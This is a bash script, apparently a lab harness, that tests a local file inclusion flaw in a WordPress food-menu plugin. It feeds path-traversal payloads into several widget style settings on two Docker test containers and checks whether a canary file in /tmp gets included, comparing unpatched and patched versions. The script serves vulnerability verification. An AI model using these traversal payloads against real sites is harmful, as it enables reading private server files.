#!/usr/bin/env bash
set -euo pipefail
cd "$(dirname "$0")"

EV="../evidence"
mkdir -p "$EV"
SUMMARY="$EV/wpc-lfi-summary.log"
: > "$SUMMARY"

P6='../../../../../../tmp/wpc-canary'
P9="$(printf '../%.0s' $(seq 1 9))tmp/wpc-canary"

T18=$(docker exec wp18 wp term get product_cat lab-menu --field=term_id --allow-root --path=/var/www/html 2>/dev/null || echo 0)
T19=$(docker exec wp19 wp term get product_cat lab-menu --field=term_id --allow-root --path=/var/www/html 2>/dev/null || echo 0)

run() {
  local cont="$1" port="$2" widget="$3" key="$4" style="$5" case_id="$6" expect="$7"
  local settings
  if [ "$key" = "food_tab_menu_style" ]; then
    local tid="$T18"
    [ "$cont" = "wp19" ] && tid="$T19"
    settings=$(printf '{"%s":"%s","food_menu_tabs":[{"post_cats":[%s],"tab_title":"Lab Tab"}],"show_pagination":"no"}' "$key" "$style" "$tid")
  else
    settings=$(printf '{"%s":"%s","show_pagination":"no"}' "$key" "$style")
  fi
  local out="$EV/wpc-lfi-$case_id.log"
  local label="$case_id | $cont | widget=$widget | $key=$style | expect=$expect"
  ./trigger.sh "$cont" "$port" "$widget" "$settings" "$out" "$label" | tee -a "$SUMMARY"
}

echo "[*] Running triggers..."

run wp18 8018 wpc-menu              food_menu_style     "$P6" "A1-wp18-menuslist-task-payload"  "CANARY"
run wp19 8019 wpc-menu              food_menu_style     "$P6" "A2-wp19-menuslist-task-payload"  "NO-CANARY"
run wp18 8018 wpc-menu              food_menu_style     "$P9" "A3-wp18-menuslist-deep-tmp"      "CANARY"
run wp19 8019 wpc-menu              food_menu_style     "$P9" "A4-wp19-menuslist-deep-tmp"      "NO-CANARY"

run wp18 8018 wpc-menu              food_menu_style     "style-1" "C1-wp18-menuslist-style1"  "NO-CANARY"
run wp19 8019 wpc-menu              food_menu_style     "style-1" "C2-wp19-menuslist-style1"  "NO-CANARY"

run wp18 8018 wpc-location-menu     food_menu_style     "$P6" "B1-wp18-locationmenu-task-payload" "CANARY"
run wp19 8019 wpc-location-menu     food_menu_style     "$P6" "B2-wp19-locationmenu-task-payload" "CANARY(if-unpatched)"
run wp18 8018 wpc-location-menu     food_menu_style     "$P9" "B3-wp18-locationmenu-deep-tmp"     "CANARY"
run wp19 8019 wpc-location-menu     food_menu_style     "$P9" "B4-wp19-locationmenu-deep-tmp"     "CANARY(if-unpatched)"

run wp18 8018 wpc-menu-tab          food_tab_menu_style "$P6" "D1-wp18-tabwidget-task-payload" "CANARY"
run wp19 8019 wpc-menu-tab          food_tab_menu_style "$P6" "D2-wp19-tabwidget-task-payload" "CANARY(if-unpatched)"
run wp18 8018 wpc-menu-tab          food_tab_menu_style "$P9" "D3-wp18-tabwidget-deep-tmp"     "CANARY"
run wp19 8019 wpc-menu-tab          food_tab_menu_style "$P9" "D4-wp19-tabwidget-deep-tmp"     "CANARY(if-unpatched)"

run wp18 8018 wpc-food-location     food_tab_menu_style "$P6" "E1-wp18-foodlocation-task-payload" "CANARY"
run wp19 8019 wpc-food-location     food_tab_menu_style "$P6" "E2-wp19-foodlocation-task-payload" "CANARY(if-unpatched)"

echo
echo "[*] Summary -> $SUMMARY"
cat "$SUMMARY"
